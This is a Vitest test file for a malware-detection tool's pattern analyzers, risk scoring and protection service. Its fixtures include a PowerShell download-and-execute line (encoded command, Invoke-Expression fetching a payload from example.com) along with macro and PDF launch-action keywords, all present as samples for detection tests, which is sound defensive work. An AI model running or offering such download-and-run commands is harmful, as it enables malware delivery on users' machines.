/**
 * Tests for the first-party detection analyzers, risk scoring and the
 * unified protection service. All local - no OS commands are executed here.
 */

import { afterEach, describe, expect, it, vi } from "vitest";
import {
  matchesPattern,
  bytePatternFindings,
  peFindings,
  documentFindings,
  scriptFindings,
  analyzeContent,
} from "../src/main/ourav/patterns.js";
import { assessRisk } from "../src/main/ourav/risk.js";
import {
  getProtectionStatus,
  startProtectionService,
  stopProtectionService,
  clearProtectionEvents,
} from "../src/main/ourav/service.js";
import type { Detection } from "../src/main/ourav/engine.js";

vi.mock("../src/main/ourav/monitors.js", () => ({
  snapshotProcesses: vi.fn(async () => ({ available: true, count: 3, flagged: [], note: "mock" })),
  snapshotNetwork: vi.fn(async () => ({ available: true, count: 2, flagged: [], note: "mock" })),
  snapshotPersistence: vi.fn(async () => ({
    available: true, count: 1,
    changes: { added: [{ source: "HKCU", name: "Test", value: "x" }], removed: [] }, note: "mock",
  })),
  snapshotIntegrity: vi.fn(async () => ({ checked: 0, changes: [], note: "mock" })),
  resetMonitorBaselines: vi.fn(),
  terminateProcess: vi.fn(async (pid: number) => ({ ok: true, message: `mock ${pid}` })),
}));

afterEach(() => {
  stopProtectionService();
  clearProtectionEvents();
  vi.clearAllMocks();
});

describe("byte-pattern rules", () => {
  it("matches exact patterns and honours wildcards", () => {
    const pattern = { id: "t", name: "t", hex: "4D 5A ?? ?? 50 45 00 00", detail: "test" };
    expect(matchesPattern(Buffer.from([0x4d, 0x5a, 0x01, 0x02, 0x50, 0x45, 0x00, 0x00]), pattern)).toBe(true);
    expect(matchesPattern(Buffer.from([0x4d, 0x5a, 0x01, 0x02, 0x50, 0x45, 0x01, 0x00]), pattern)).toBe(false);
    expect(matchesPattern(Buffer.from([0x00]), pattern)).toBe(false);
  });

  it("identifies container and document headers", () => {
    expect(bytePatternFindings(Buffer.from("PK\x03\x04rest")).some((f) => f.rule === "pattern:pk-zip")).toBe(true);
    expect(bytePatternFindings(Buffer.from("%PDF-1.7")).some((f) => f.rule === "pattern:pdf-header")).toBe(true);
    expect(bytePatternFindings(Buffer.from("hello world"))).toEqual([]);
  });
});

describe("format analyzers", () => {
  it("flags suspicious PE section names without claiming maliciousness", () => {
    // Minimal PE: MZ, e_lfanew at 0x3c, PE signature, 1 section named .UPX0.
    const data = Buffer.alloc(0x200);
    data.write("MZ", 0);
    data.writeUInt32LE(0x80, 0x3c);
    data.writeUInt32LE(0x00004550, 0x80);
    data.writeUInt16LE(1, 0x80 + 6); // one section
    data.writeUInt16LE(224, 0x80 + 20); // optional header size
    const sections = 0x80 + 24 + 224;
    data.write(".UPX0", sections, 8);
    const findings = peFindings(data);
    expect(findings.some((f) => f.rule === "pe-packer-section" && f.severity === "suspicious")).toBe(true);
  });

  it("flags macro keywords in an OLE2 document", () => {
    const data = Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.from("VBA AutoOpen CreateObject Shell(")]);
    const findings = documentFindings(data, "invoice.doc");
    expect(findings.some((f) => f.rule === "ole2-vba-project")).toBe(true);
    expect(findings.some((f) => f.rule === "ole2-macro-behavior")).toBe(true);
  });

  it("flags embedded PDF JavaScript and launch actions", () => {
    const data = Buffer.from("%PDF-1.7 /JavaScript /JS (app.alert(1)) /Launch");
    const findings = documentFindings(data, "flyer.pdf");
    expect(findings.some((f) => f.rule === "pdf-javascript")).toBe(true);
    expect(findings.some((f) => f.rule === "pdf-launch-action")).toBe(true);
  });

  it("flags obfuscation chains in scripts", () => {
    const data = Buffer.from(`powershell -enc ${"QQ==".repeat(80)}; Invoke-Expression (New-Object Net.WebClient).DownloadString("http://example.com/payload")`);
    const findings = scriptFindings(data, "install.ps1");
    expect(findings.some((f) => f.rule === "script-encoder-chain")).toBe(true);
    expect(findings.some((f) => f.rule === "script-urls")).toBe(true);
  });

  it("combines analyzers into one review-only finding set", () => {
    const data = Buffer.concat([Buffer.from("%PDF-1.7"), Buffer.from("A".repeat(300))]);
    const findings = analyzeContent("flyer.pdf", data);
    expect(findings.length).toBeGreaterThan(0);
    for (const f of findings) expect(["suspicious", "info"]).toContain(f.severity);
  });
});

describe("risk scoring", () => {
  const detection = (severity: Detection["severity"], rule: string): Detection => ({
    path: "/x", name: "x", rule, severity, detail: "d", source: "heuristic",
  });

  it("reserves 'malicious' for signature matches only", () => {
    expect(assessRisk([]).verdict).toBe("no-signals");
    expect(assessRisk([detection("malicious", "sig:eicar")]).verdict).toBe("malicious");
    const many = Array.from({ length: 10 }, (_, i) => detection("suspicious", `rule-${i}`));
    expect(assessRisk(many).verdict).toBe("high-risk-review");
    expect(assessRisk([detection("info", "pdf-header")]).verdict).toBe("low");
  });

  it("explains its score with contributors", () => {
    const result = assessRisk([detection("suspicious", "pe-packer-section"), detection("info", "pe-overlay")]);
    expect(result.score).toBeGreaterThan(0);
    expect(result.contributors.map((c) => c.rule)).toContain("pe-packer-section");
    expect(result.summary.length).toBeGreaterThan(0);
  });
});

describe("protection service", () => {
  it("starts, records events, and stops cleanly", async () => {
    const started = startProtectionService(15, []);
    expect(started.started).toBe(true);
    // start() kicks off the first cycle in the background; wait for it.
    await vi.waitFor(() => expect(getProtectionStatus().processesChecked).toBe(3), { timeout: 3000, interval: 20 });
    const status = getProtectionStatus();
    expect(status.running).toBe(true);
    expect(status.processesChecked).toBe(3);
    expect(status.connectionsChecked).toBe(2);
    expect(status.events.some((e) => e.kind === "persistence-change")).toBe(true);
    expect(stopProtectionService().ok).toBe(true);
    expect(getProtectionStatus().running).toBe(false);
  });
});
